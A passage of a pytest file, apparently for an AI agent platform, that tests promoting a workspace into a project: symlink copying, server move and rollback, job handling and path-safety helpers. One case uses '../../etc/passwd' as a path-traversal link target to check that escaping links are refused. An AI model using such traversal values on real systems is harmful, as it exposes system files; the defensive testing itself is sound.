    assert not svc._moving and svc._entry_state(svc._load()["c-1:api"]) is True


async def test_an_error_outside_a_finish_rolls_back_every_server_still_stopped(tmp_path, scope, monkeypatch):
    """r3 F4: a dead server's re-key raises before the live one of the same folder is finished — the live one is
    rolled back from its stopped state (its kept row replaced by the original's start), nothing stays moving."""
    store, c = _conv_ctx(tmp_path)
    scope(c)
    _app(tmp_path / "ws")
    await _srv(c, "dead", 8101, APP_CMD + " --name dead")
    _make_dead(tmp_path, _key(tmp_path, "dead"))
    await _srv(c, "api", 8102, APP_CMD + " --name api")

    def boom(*a, **k):
        raise RuntimeError("rekey")
    monkeypatch.setattr(R, "_follow_dead", boom)
    await P.tool_manage_projects(c, action="promote_from_context", title="Late")
    svc, _ = R._supervisors(c)
    regs = _services(tmp_path)
    akey = _key(tmp_path, "api")
    assert not svc._moving and not any(e.get("moving") for e in regs.values())
    assert svc._entry_state(regs[akey]) is True and regs[akey]["port"] == 8102
    assert registry_for(c).live_by_name("conversation:conv9", "api") is not None


async def test_a_rollback_after_a_finished_start_brings_the_saved_state_back(tmp_path, scope, monkeypatch):
    """r3 F4: the move finished (its saved state moved to the project's key), then an error — the rollback moves
    the state back with the original."""
    store, c = _conv_ctx(tmp_path)
    scope(c)
    _app(tmp_path / "ws")
    await _srv(c)
    key = _key(tmp_path, "api")
    svc, _ = R._supervisors(c)
    real_after = R._after_move
    stems = {}
    real_stop = S.ServiceSupervisor.move_stop

    def stop(self_, k, pid, *a, **kw):
        _nk, old_stem, new_stem = self_._move_target(k, pid)
        stems.update(old=old_stem, new=new_stem)
        d = tmp_path / "ws" / ".services" / "state" / old_stem
        d.mkdir(parents=True, exist_ok=True)
        (d / "db.sqlite").write_text("CONV\n")
        return real_stop(self_, k, pid, *a, **kw)

    def after(*a, **k):
        raise OSError("after")
    monkeypatch.setattr(S.ServiceSupervisor, "move_stop", stop)
    monkeypatch.setattr(R, "_after_move", after)
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="State back"))
    st = tmp_path / "ws" / ".services" / "state"
    assert "rolled back" in res["runs"] and key in _services(tmp_path)
    assert (st / stems["old"] / "db.sqlite").read_text() == "CONV\n" and not (st / stems["new"]).exists()
    del real_after


# ---------------------------------------------------------------- review r4

async def test_links_in_the_copied_folder_are_recreated_never_followed(tmp_path, scope):
    """r4 F1: fails where every link was dropped — an npm / venv app could not start from the copy."""
    store, c = _conv_ctx(tmp_path)
    scope(c)
    ws = tmp_path / "ws"
    _app(ws)
    a = ws / "app"
    (a / "node_modules" / "vite" / "bin").mkdir(parents=True)
    (a / "node_modules" / "vite" / "bin" / "vite.js").write_text("//\n")
    (a / "node_modules" / ".bin").mkdir()
    (a / ".venv" / "bin").mkdir(parents=True)
    (ws / "site").mkdir()
    (ws / "site" / "x.html").write_text("s\n")
    links = {"node_modules/.bin/vite": "../vite/bin/vite.js",        # inside, relative: same text
             ".venv/bin/python": "/usr/bin/python3",                  # a system path: same text
             "abs_util.py": "/workspace/app/lib/util.py",             # inside, absolute: the project's copy
             "site_link": "../site/x.html",                           # another part of the workspace: skipped
             "abs_site": "/workspace/site/x.html",                    # (absolute): skipped
             "root_link": "/workspace"}                               # the workspace root: skipped
    for rel, tgt in links.items():
        os.symlink(tgt, a / rel)
    await _srv(c, cmd="cd /workspace/app && node_modules/.bin/vite --port $PORT")
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Vite"))
    pid = res["promoted"]
    cp = ws / "projects" / pid / "app"
    assert os.readlink(cp / "node_modules" / ".bin" / "vite") == "../vite/bin/vite.js"
    assert os.readlink(cp / ".venv" / "bin" / "python") == "/usr/bin/python3"
    assert os.readlink(cp / "abs_util.py") == f"/workspace/projects/{pid}/app/lib/util.py"
    skipped = "\n".join(res.get("not_copied") or [])
    for rel in ("site_link", "abs_site", "root_link"):
        assert not os.path.lexists(cp / rel)
        assert f"app/{rel} (a link into another part of the workspace — not copied)" in skipped
    assert all(os.readlink(a / rel) == tgt for rel, tgt in links.items())          # the originals untouched
    assert f"{pid}:api" in _services(tmp_path)


@pytest.mark.parametrize("target,inside", [("lib", True), ("../../etc/passwd", False), ("../app/main.py", True),
                                           ("../../app2/x", False), ("/workspace/app", True), ("/usr/lib", True),
                                           ("/workspace/projects/p/x", False)])
def test_where_a_copied_link_points(target, inside):
    pc = P.PromotionCopy.__new__(P.PromotionCopy)
    pc.pid = "p1"
    got = pc._link_target("app/sub/l", target, "app")
    assert (got is not None) is inside
    if got is not None and target.startswith("/workspace/"):
        assert got == "/workspace/projects/p1/app" + target[len("/workspace/app"):]
    elif got is not None:
        assert got == target


async def test_a_copied_virtualenv_that_names_the_original_folder_is_said(tmp_path, scope):
    """r4 F1: the copied venv's scripts still name /workspace/app — never rewritten; one line says so."""
    store, c = _conv_ctx(tmp_path)
    scope(c)
    ws = tmp_path / "ws"
    _app(ws)
    (ws / "app" / ".venv" / "bin").mkdir(parents=True)
    (ws / "app" / ".venv" / "bin" / "pip").write_text("#!/workspace/app/.venv/bin/python\nimport pip\n")
    await _srv(c)
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Venv"))
    pid = res["promoted"]
    assert res["original_path_note"] == ("some files in app/ name the original path (e.g. a virtualenv) — recreate it "
                                         "in the project if the app must not use the original.")
    assert (ws / "projects" / pid / "app" / ".venv" / "bin" / "pip").read_text().startswith("#!/workspace/app/")


@pytest.mark.parametrize("name,text", [("bin/run", "#!/usr/bin/env python\n# /workspace/app later\n"),
                                       ("bin/run", "#!/workspace/app2/bin/python\n"),
                                       ("lib/x.py", "#!/workspace/app/.venv/bin/python\n")])
async def test_no_original_path_line_without_a_named_original(tmp_path, scope, name, text):
    store, c = _conv_ctx(tmp_path)
    scope(c)
    ws = tmp_path / "ws"
    _app(ws)
    (ws / "app" / name).parent.mkdir(parents=True, exist_ok=True)
    (ws / "app" / name).write_text(text)
    await _srv(c)
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="NoVenv"))
    assert "original_path_note" not in res


async def test_a_live_job_stays_and_its_folder_is_not_copied(tmp_path, scope):
    """r4 F2: fails where the live job became the project's run while it kept writing the conversation's folder,
    and that folder was copied under it."""
    store, c = _conv_ctx(tmp_path)
    scope(c)
    _app(tmp_path / "ws")
    await _write(c, "app/out.txt", "o\n")
    await _write(c, "notes.md", "n\n")
    await _srv(c)
    reg = registry_for(c)
    jid = reg.add(name="worker", place="workspace", lifetime="job", command="cd /workspace/app && python worker.py",
                  port=None, owner="conversation:conv9", origin="owner", backend="jobs", backend_ref="job-12345678")
    key = _key(tmp_path, "api")
    tok = _services(tmp_path)[key]["token"]
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Job"))
    pid = res["promoted"]
    assert reg.live_by_name("conversation:conv9", "worker")["run_id"] == jid
    assert "job worker is still running in the conversation; collect it there" in res["runs"]
    assert "a job is still running in app/ (job worker)" in res["runs"]
    assert _services(tmp_path)[key]["token"] == tok                                    # the server never stopped
    assert not (tmp_path / "ws" / "projects" / pid / "app").exists()
    assert (tmp_path / "ws" / "projects" / pid / "notes.md").exists()
    assert "app/out.txt (a job is still running in app/ (job worker))" in res["not_copied"]


def _moving_pair(tmp_path, n=1):
    svc = S.get_service_supervisor(_sandbox(tmp_path))
    for i in range(n):
        assert "Error" not in str(svc.start(f"s{i}", CMD, project_id="c-1", port=8101 + i))
    h = svc.move_stop("c-1:s0", "p1", svc._load()["c-1:s0"]["token"])
    assert h["ok"]
    return svc, h


def test_a_row_being_moved_is_never_dated_dead_or_aged(tmp_path):
    svc, h = _moving_pair(tmp_path)
    try:
        assert svc.dead_entries() == [] and svc.age_dead_entries(max_age_s=-1) == []
        assert svc.entry_states()["c-1:s0"] is None and svc.reconcile()["dead"] == []
        assert not svc._load()["c-1:s0"].get("dead_since")
    finally:
        svc.move_abort(h)


def test_a_row_being_moved_holds_its_place_under_the_cap(tmp_path, monkeypatch):
    svc, h = _moving_pair(tmp_path)
    try:
        monkeypatch.setattr(svc, "_max_services", lambda: 1)
        out = str(svc.start("other", CMD, project_id="c-2"))
        assert "c-2:other" not in svc._load(), out
    finally:
        svc.move_abort(h)


def test_stop_all_leaves_a_row_being_moved_and_says_so(tmp_path):
    svc, h = _moving_pair(tmp_path, n=2)
    try:
        out = str(svc.stop_all(all_projects=True))
        assert "Not stopped (being moved to a project — try again shortly): c-1:s0." in out
        assert svc._load()["c-1:s0"]["moving"] == "p1:s0"
        assert "c-1:s1" in out.split("Not stopped")[0]                     # the other one was stopped
    finally:
        svc.move_abort(h)
    svc2, h2 = _moving_pair(tmp_path / "b")
    try:
        assert "being moved" in str(svc2.stop_all(all_projects=True))
    finally:
        svc2.move_abort(h2)


def test_rekey_refuses_a_row_being_moved_and_drops_a_stale_mark(tmp_path):
    svc, h = _moving_pair(tmp_path)
    tok = svc._load()["c-1:s0"]["token"]
    assert svc.rekey("c-1:s0", "p2", tok) is None                  # moving now: not re-keyed under the move
    with svc._moving_lock:
        svc._moving.clear()                                          # the agent stopped mid-move
    nk = svc.rekey("c-1:s0", "p2", tok)
    assert nk == "p2:s0" and "moving" not in svc._load()[nk]


def test_a_rollback_that_cannot_stop_the_new_start_drops_the_kept_row(tmp_path, monkeypatch):
    svc, h = _moving_pair(tmp_path)
    reg = svc._load()
    reg["p1:s0"] = dict(reg["c-1:s0"], token="new", project_id="p1", pid=4242)
    reg["p1:s0"].pop("moving")
    svc._save(reg)
    monkeypatch.setattr(svc, "_entry_state", lambda e, **k: True if e.get("token") == "new" else False)
    monkeypatch.setattr(svc, "stop", lambda *a, **k: "Error: survived")
    res = svc.move_abort(h)
    assert res["rolled_back"] is False and "c-1:s0" not in svc._load() and not svc._moving


async def test_a_broken_off_move_whose_original_does_not_come_back_marks_the_run_failed(tmp_path, scope,
                                                                                       monkeypatch):
    store, c = _conv_ctx(tmp_path)
    scope(c)
    _app(tmp_path / "ws")
    await _srv(c)
    monkeypatch.setattr(R, "_after_move", lambda *a, **k: (_ for _ in ()).throw(OSError("after")))
    real = S.ServiceSupervisor.start

    def start(self_, name, command, *a, **k):
        if "/workspace/projects/" not in command:
            return "Error: the original crashed"
        return real(self_, name, command, *a, **k)
    monkeypatch.setattr(S.ServiceSupervisor, "start", start)
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Down"))
    row = registry_for(c).latest_by_name("conversation:conv9", "api")
    assert "the original could NOT be restarted" in res["runs"]
    assert row["state"] == "failed" and "`run restart name=api`" in row["state_note"]


async def test_recreated_links_count_against_the_copy_bound(tmp_path, scope, monkeypatch):
    monkeypatch.setattr(P, "PROMOTION_COPY_MAX_FILES", 4)
    store, c = _conv_ctx(tmp_path)
    scope(c)
    ws = tmp_path / "ws"
    _app(ws)                                                         # 2 files
    for n in ("l1", "l2"):
        os.symlink("main.py", ws / "app" / n)                          # + 2 links = the bound
    await _write(c, "notes.md", "n\n")
    await _srv(c)
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Bound links"))
    assert "notes.md (over the promotion's copy bound)" in res["not_copied"]


async def test_a_job_running_from_the_workspace_root_blocks_no_folder(tmp_path, scope):
    store, c = _conv_ctx(tmp_path)
    scope(c)
    _app(tmp_path / "ws")
    await _srv(c)
    registry_for(c).add(name="rootjob", place="workspace", lifetime="job", command="python tool.py", port=None,
                        owner="conversation:conv9", origin="owner", backend="jobs", backend_ref="job-87654321")
    res = json.loads(await P.tool_manage_projects(c, action="promote_from_context", title="Root job"))
    assert f"{res['promoted']}:api" in _services(tmp_path) and res["copied_folders"] == ["app"]


def test_link_helpers_never_go_through_a_swapped_parent(tmp_path):
    from ghost_agent.utils.host_paths import readlink_under, symlink_under
    root, outside = tmp_path / "ws", tmp_path / "host"
    root.mkdir()
    outside.mkdir()
    os.symlink(outside, root / "a")                                   # a parent that is a link
    with pytest.raises(OSError):
        symlink_under(root.resolve(), root.resolve() / "a" / "l", "x")
    assert not os.path.lexists(outside / "l")
    os.symlink("t", outside / "m")
    with pytest.raises(OSError):
        readlink_under(root.resolve(), root.resolve() / "a" / "m")
    symlink_under(root.resolve(), root.resolve() / "b" / "c" / "l", "../x")
    assert readlink_under(root.resolve(), root.resolve() / "b" / "c" / "l") == "../x"
    with pytest.raises(FileExistsError):
        symlink_under(root.resolve(), root.resolve() / "b" / "c" / "l", "y")


def test_the_moving_keys_are_read_under_their_lock(tmp_path):
    """r4: a reader iterating `_moving` while a move adds or drops a key raised "dictionary changed size"."""
    svc = S.get_service_supervisor(_sandbox(tmp_path))
    unlocked = []

    class Guarded(dict):
        def __iter__(self):
            if not svc._moving_lock.locked():
                unlocked.append(1)
            return super().__iter__()
    svc._moving = Guarded({"c-1:s0": "p1:s0", "p1:s0": "c-1:s0"})
    assert svc.is_moving("C-1:S0") and "being moved" in str(svc.restart("c-1:s0"))
    assert unlocked == []
    svc._moving = {}


# ---------------------------------------------------------------- review r5

def _bare_copy(root=None):
    pc = P.PromotionCopy.__new__(P.PromotionCopy)
    pc.pid = "p1"
    if root is not None:
        pc.root = Path(root).resolve()
    return pc


@pytest.mark.parametrize("target", ["//workspace/site/x", "///workspace//site/x", "/usr/../workspace/site"])
def test_an_absolute_link_is_judged_on_its_collapsed_path(target):
    assert _bare_copy()._link_target("app/l", target, "app") is None


def test_a_relative_link_is_judged_where_it_really_resolves(tmp_path):
    """r5: fails where `s/s/s/../../../site/x` was judged by its text (app/site/x, kept) — through `s -> .` it
    reaches another part of the workspace."""
    ws = tmp_path / "ws"
    (ws / "app" / "node_modules" / ".bin").mkdir(parents=True)
    (ws / "app" / "node_modules" / "vite" / "bin").mkdir(parents=True)
    (ws / "site").mkdir()
    os.symlink(".", ws / "app" / "s")
    os.symlink("s/s/s/../../../site/x", ws / "app" / "l")
    os.symlink("/workspace/site", ws / "app" / "abs_site")              # an absolute link on the way
    os.symlink("/workspace/app", ws / "app" / "abs_app")
    os.symlink("b", ws / "app" / "a")                                   # a loop: never resolved
    os.symlink("a", ws / "app" / "b")
    pc = _bare_copy(ws)
    assert pc._link_target("app/s", ".", "app") == "."
    assert pc._link_target("app/l", "s/s/s/../../../site/x", "app") is None
    assert pc._link_target("app/m", "a/x", "app") is None
    assert pc._link_target("app/node_modules/.bin/vite", "../vite/bin/vite.js", "app") == "../vite/bin/vite.js"
    assert pc._link_target("app/n", "s/node_modules", "app") == "s/node_modules"     # a link that stays inside
    assert pc._link_target("app/o", "/workspace/app/s/node_modules", "app") == "/workspace/projects/p1/app/node_modules"
    assert _bare_copy()._link_target("app/l", "s/../x", "app") is None              # unread `s`: not judged
    assert pc._link_target("app/q", "abs_site/x", "app") is None                    # through /workspace/site
    assert pc._link_target("app/q", "abs_app/lib", "app") == "abs_app/lib"
    # climbs out and back in by another way: the copy (one level deeper) would resolve it elsewhere
    assert pc._link_target("app/q", "../../workspace/app/x", "app") is None


def test_a_link_chain_of_forty_hops_resolves_and_forty_one_does_not(tmp_path):
    ws = tmp_path / "ws"
    (ws / "app").mkdir(parents=True)
    for i in range(41):
        os.symlink(f"h{i + 1}", ws / "app" / f"h{i}")
    (ws / "app" / "h41").write_text("x\n")
    pc = _bare_copy(ws)
    assert pc._link_target("app/z", "h1", "app") == "h1"                # 40 links on the way
    assert pc._link_target("app/z", "h0", "app") is None                # 41


def test_a_start_racing_the_move_stop_is_refused_under_the_lock(tmp_path, monkeypatch):
    """r5: fails where start checked `_moving` only before taking the lock — a start that passed it while move_stop
    stopped the process ran after it: a second copy of the moving server."""
    import time as _t
    svc = S.get_service_supervisor(_sandbox(tmp_path))
    assert "Error" not in str(svc.start("api", CMD, project_id="c-1", port=8101))
    tok = svc._load()["c-1:api"]["token"]
    in_stop, go = threading.Event(), threading.Event()
    real_stop = S.ServiceSupervisor.stop

    def slow_stop(self_, name, *a, **k):
        if name == "c-1:api" and not in_stop.is_set():
            in_stop.set()
            go.wait(5)
        return real_stop(self_, name, *a, **k)
    monkeypatch.setattr(S.ServiceSupervisor, "stop", slow_stop)
    res, out = {}, {}
    t = threading.Thread(target=lambda: res.setdefault("h", svc.move_stop("c-1:api", "p1", tok)))
    t.start()
    assert in_stop.wait(5)
    t2 = threading.Thread(target=lambda: out.setdefault("s", svc.start("api", CMD, project_id="c-1", port=8101)))
    t3 = threading.Thread(target=lambda: out.setdefault("x", svc.stop("c-1:api")))
    t2.start()
    t3.start()
    _t.sleep(0.2)
    go.set()
    for th in (t, t2, t3):
        th.join(5)
    try:
        assert res["h"]["ok"]
        assert "is being moved to a project" in str(out["s"]) and "is being moved to a project" in str(out["x"])
        assert svc._load()["c-1:api"]["moving"] == "p1:api"
    finally:
        svc.move_abort(res["h"])


def test_a_folder_copy_that_fails_part_way_gives_everything_back(tmp_path, monkeypatch):
    """r5: fails where the failed copy kept its share of the bound and left the empty folders it made."""
    ws = tmp_path / "ws"
    for f in ("app/a.py", "app/lib/b.py", "app/lib/deep/c.py", "app/n1/n2/d.py", "app/pre/e.py", "app/z.py"):
        (ws / f).parent.mkdir(parents=True, exist_ok=True)
        (ws / f).write_text("xx\n")
    (ws / "projects" / "p1" / "app" / "lib").mkdir(parents=True)              # existed before: stays
    (ws / "projects" / "p1" / "app" / "lib" / "keep.txt").write_text("k\n")
    (ws / "projects" / "p1" / "app" / "pre").mkdir()                         # existed before, EMPTY: stays
    pc = _bare_copy(ws)
    pc.files_left, pc.bytes_left = 100, 10 ** 6
    pc.planned, pc._sized, pc.skipped, pc.copied, pc.folders, pc.job_folders, pc.path_notes = {}, {}, {}, [], [], {}, []
    real = P.PromotionCopy._copy_one

    def one(self_, rel):
        return "could not be copied (test)" if rel.endswith("z.py") else real(self_, rel)
    monkeypatch.setattr(P.PromotionCopy, "_copy_one", one)
    why = pc.copy_folder("app")
    assert why and "z.py" in why
    assert (pc.files_left, pc.bytes_left) == (100, 10 ** 6) and pc.copied == [] and pc.folders == []
    p = ws / "projects" / "p1" / "app"
    assert sorted(str(x.relative_to(p)) for x in p.rglob("*")) == ["lib", "lib/keep.txt", "pre"]


def test_rmdir_under_removes_only_an_empty_folder_and_never_through_a_link(tmp_path):
    from ghost_agent.utils.host_paths import rmdir_under
    root = (tmp_path / "ws")
    (root / "e").mkdir(parents=True)
    (root / "f").mkdir()
    (root / "f" / "x").write_text("x\n")
    (tmp_path / "host" / "d").mkdir(parents=True)
    os.symlink(tmp_path / "host", root / "l")
    r = root.resolve()
    assert rmdir_under(r, r / "e") is True and not (root / "e").exists()
    assert rmdir_under(r, r / "f") is False and (root / "f" / "x").exists()
    with pytest.raises(OSError):
        rmdir_under(r, r / "l" / "d")
    assert (tmp_path / "host" / "d").is_dir()
    assert rmdir_under(r, r / "l") is False and os.path.islink(root / "l")


def test_verify_release_is_a_visible_action_the_model_can_find():
    """live check 12-10: the model looked for verify_release and could not find it — it must be in the tool's
    action enum and named in its description, within the 7000-character budget"""
    d = P.MANAGE_PROJECTS_TOOL_DEF
    assert "verify_release" in d["function"]["parameters"]["properties"]["action"]["enum"]
    assert "verify_release (read-only)" in d["function"]["description"]
    assert len(json.dumps(d)) < 7000


async def test_a_write_named_by_its_sandbox_path_is_recorded_for_the_promotion(tmp_path, scope):
    """live check 12-10: `file_system write path=/workspace/notes.md` (the sandbox path) recorded nothing, so the
    promotion copied no written files"""
    store, c = _conv_ctx(tmp_path)
    scope(c)
    await _write(c, "/workspace/sub/notes.md", "n\n")
    await _write(c, "rel.md", "r\n")
    seen = store.workspace_paths(f"conversation:{c.conversation_key}")
    assert seen.get("sub/notes.md") == {"write"} and seen.get("rel.md") == {"write"}


def test_the_hook_names_the_file_the_write_used_inside_a_pinned_project(tmp_path):
    """review: with a project pinned sandbox_dir is projects/<id>; /workspace/projects/<id>/a.md is that folder's
    a.md — the hook must not double the project path"""
    from ghost_agent.tools.file_system import _hook_full_path, _get_safe_path
    root = tmp_path / "ws"; scoped = root / "projects" / "abc123"; scoped.mkdir(parents=True)
    for p in ("/workspace/projects/abc123/a.md", "/workspace/a.md", "b.md"):
        assert _hook_full_path(scoped, p) == Path(_get_safe_path(scoped, p)).resolve()
    assert _hook_full_path(scoped, "/workspace/projects/abc123/a.md") == (scoped / "a.md").resolve()
